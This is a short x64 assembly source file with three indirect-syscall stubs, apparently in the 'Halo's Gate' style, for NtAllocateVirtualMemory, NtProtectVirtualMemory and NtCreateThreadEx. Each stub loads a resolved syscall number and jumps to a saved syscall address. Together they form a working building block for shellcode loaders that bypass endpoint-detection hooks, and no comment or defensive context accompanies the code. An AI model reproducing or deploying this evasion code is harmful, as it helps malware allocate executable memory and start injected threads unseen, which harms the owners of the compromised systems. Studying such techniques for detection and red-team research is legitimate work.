bits 64
default rel

section .data
extern NtAllocateVirtualMemorySSN
extern NtProtectVirtualMemorySSN
extern NtCreateThreadExSSN
extern NtAllocateVirtualMemoryAddress
extern NtProtectVirtualMemoryAddress
extern NtCreateThreadExAddress

section .text
global ft_NtAllocateVirtualMemoryHalo
global ft_NtProtectVirtualMemoryHalo
global ft_NtCreateThreadExHalo

ft_NtAllocateVirtualMemoryHalo:
    mov r10, rcx
    mov eax, dword [NtAllocateVirtualMemorySSN]
    jmp qword [NtAllocateVirtualMemoryAddress]

ft_NtProtectVirtualMemoryHalo:
    mov r10, rcx
    mov eax, dword [NtProtectVirtualMemorySSN]
    jmp qword [NtProtectVirtualMemoryAddress]

ft_NtCreateThreadExHalo:
    mov r10, rcx
    mov eax, dword [NtCreateThreadExSSN]
    jmp qword [NtCreateThreadExAddress]
